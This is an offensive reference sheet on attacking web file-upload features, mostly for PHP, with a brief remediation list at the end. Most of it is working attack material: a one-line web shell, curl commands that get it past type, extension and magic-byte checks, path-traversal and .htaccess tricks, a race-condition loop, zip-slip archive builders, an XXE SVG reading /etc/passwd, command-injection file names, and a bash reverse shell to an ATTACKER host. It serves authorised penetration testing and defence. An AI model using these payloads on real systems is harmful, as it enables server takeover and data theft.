---
title: File upload — Reference
brand: File <span>upload</span>
tagline: File upload reference · by what the server checks
sub: Somebody keeps your file. What did they look at, where did they put it, and who opens it next
---
A practical reference for attacking **file uploads**. It is organised by what the server
checks and by what happens to the file afterwards. Use only on systems you are authorized to
test. Examples are for PHP: the same ideas apply to any stack with its own extensions.

# Workflow

```
1. Upload a real picture. Note the field name, where the file ends up and what it is called.
2. Can you reach the file? Is the folder one where code runs?
3. Upload a harmless .php (<?php echo 7*6; ?>). Read the refusal: which check said no?
4. Change one thing at a time: the request (not the page), the Content-Type, the extension,
   the first bytes.
5. Kept but not run: can the name be a path? Is there an archive, a second step, a config file?
6. Not run at all: what reads the file later? A parser, a converter, a browser, a shell.
```

A web shell with no quotes in it (they break in names, logs and some filters):

```php
<?php system($_GET[0]); ?>
```

# Which check is it {#which}

| You change | It is accepted | The check is |
|---|---|---|
| nothing, but send it with curl | yes | in the browser only |
| `Content-Type` of the part to `image/png` | yes | the declared type |
| the extension to `.jpg` | yes | the extension |
| the first bytes to `GIF89a` | yes | the content (magic bytes) |
| everything above and it is still refused | | the image is parsed or redrawn |

# Only the browser checks {#client-side}

```bash
curl -F 'file=@shell.php' http://TARGET/upload
```

Or let the page send a real picture and change the name and the body in a proxy. `accept=`,
`onsubmit` and disabled buttons are not validation.

# The declared type {#content-type}

```bash
curl -F 'file=@shell.php;type=image/png' http://TARGET/upload
```

`$_FILES[...]['type']` is the `Content-Type` line of the part. The client writes it.

# The extension {#extension}

| The check | What gets through |
|---|---|
| a list of banned extensions | `.phtml` `.phar` `.pht` `.php5` `.php7` `.phps` `.inc` · whatever the server also runs |
| case-sensitive | `.pHp` `.PHP` (only where the server runs them: Windows, or a careless handler) |
| "contains .jpg" (pattern not anchored) | `shell.jpg.php` |
| "ends in .jpg", and the server runs anything with `.php` in it | `shell.php.jpg` (old `AddHandler` setups) |
| removes `.php` once | `shell.p.phphp` · `shell.ph.phpp` |
| compares the name, the file system trims it | `shell.php.` · `shell.php ` · `shell.php::$DATA` (Windows) |
| old PHP (< 5.3.4) | `shell.php%00.jpg` |
| an allow list, checked properly | not this way: look at the name as a path, at archives, at what opens the file |

Which extensions run depends on the server. A stock Debian Apache runs `.php`, `.phtml` and
`.phar`. Find out with a harmless file per extension:

```bash
for e in php phtml phar pht php5 php7 phps inc; do
  printf '<?php echo 7*6; ?>' > t.$e; curl -s -o /dev/null -F "file=@t.$e" http://TARGET/upload
  printf '%s: ' $e; curl -s http://TARGET/uploads/t.$e; echo
done
```

Other stacks: `.jsp` `.jspx` `.war` (Java) · `.asp` `.aspx` `.ashx` `.config` (IIS) · `.cgi` `.pl` · `.shtml` (SSI).

# The content {#magic-bytes}

```bash
printf 'GIF89a<?php system($_GET[0]); ?>' > scan.php            # starts like a GIF
exiftool -Comment='<?php system($_GET[0]); ?>' real.jpg          # a real picture with the code in a comment
```

| First bytes | Type |
|---|---|
| `GIF87a` · `GIF89a` | GIF |
| `\x89PNG\r\n\x1a\n` | PNG |
| `\xFF\xD8\xFF` | JPEG |
| `%PDF-` | PDF |
| `PK\x03\x04` | zip (and docx, xlsx, jar, apk) |

`getimagesize()`, `mime_content_type()` and `finfo` all look at the start of the file. A
picture that is redrawn (GD, ImageMagick) loses comments and trailing data: the code has to
survive the redraw (PNG `IDAT` or `PLTE` chunks), or go another way.

# The name is a path {#name-is-a-path}

When the file is kept in a folder that runs nothing, or served from another host, the content
does not matter and the destination does.

```bash
curl -F 'file=@shell.php' -F 'save_as=../shell.php' http://TARGET/upload
curl -F 'file=@shell.php;filename="../shell.php"' http://TARGET/upload        # when the app uses the raw name
```

PHP itself removes the folders from the uploaded name (`$_FILES[...]['name']`), so look for a
second field: "save as", "title", "folder", "album", a user id in the path. Also worth
writing: `.htaccess` (`AddType application/x-httpd-php .jpg`), `.user.ini`
(`auto_prepend_file=shell.jpg`), `web.config`, a template or a file the site includes, an
`authorized_keys`.

# Kept, then checked, then deleted {#race}

```bash
curl -s -o /dev/null -F 'file=@shell.php' http://TARGET/upload &
for i in $(seq 50); do curl -s 'http://TARGET/uploads/shell.php?0=id' && break; done
```

Signs: the refusal takes a while, or the antivirus is mentioned. Make the window wider with a
bigger file. Once you run anything, write a second shell somewhere that is not cleaned.

# Archives {#archives}

```bash
python3 -c "import zipfile; z=zipfile.ZipFile('slip.zip','w'); z.writestr('../../shell.php', open('shell.php').read()); z.close()"
ln -s /etc/passwd link.txt && zip --symlinks link.zip link.txt        # a link that is followed after unpacking
tar cf slip.tar --transform 's,^,../../,' shell.php
```

The name of an entry is data. If it is joined to the destination folder as it comes, `../`
leaves the folder (zip slip). Also: links inside archives, and archives that unpack to
gigabytes.

# Nothing runs {#not-run}

A file that is kept and never run can still be read by something.

| The file | Who reads it | What happens |
|---|---|---|
| SVG, DOCX, XLSX, any XML | an XML parser with entities on | XXE: files, internal requests |
| SVG, HTML | another user's browser, same site | stored XSS |
| a picture | ImageMagick, GhostScript, ffmpeg, exiftool | their own bugs: file read, commands |
| HTML or a URL turned into a PDF | a headless browser | server-side requests, local files |
| CSV | a spreadsheet | formula injection |
| a PHP session, a pickle, a serialized object | the application | deserialization |
| anything, with LFI elsewhere | `include` | your code runs after all |

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"><title>&x;</title></svg>
```

# The name is the payload {#name-is-payload}

The name of the file is input too, and it is often trusted more than the content.

```
x;id;#.jpg                      the name reaches a shell (convert, file, exiftool, a checksum, clamscan)
$(id).jpg    `id`.jpg           the same, where ; is refused
<img src=x onerror=alert(1)>.jpg      the name is shown in a page
a' OR 1=1-- -.jpg               the name is stored with a query
../../x.jpg                     the name is used as a path
```

No slash can survive in an uploaded name. Commands that need one: `cd ..`, `${HOME}`,
`$(printf '\57')`, or base64: `echo aWQgL2V0Yw== | base64 -d | sh`.

# From a web shell to a shell

```bash
curl -G http://TARGET/uploads/shell.php --data-urlencode "0=bash -c 'bash -i >& /dev/tcp/ATTACKER/443 0>&1'"
```

# Reporting and fixing

- Show the request, the address of the kept file and one harmless command (`id`).
- Generate the stored name. Never use the client's name, extension or type for anything.
- An allow list of extensions, checked on the generated name, plus the content.
- Keep uploads outside the web root, or in a folder (better: a host) where nothing runs.
- Unpack archives entry by entry with the resolved path checked against the destination.
- Parsers with entities and network off. No file name in a command line: pass arguments as a
  list, never through a shell.
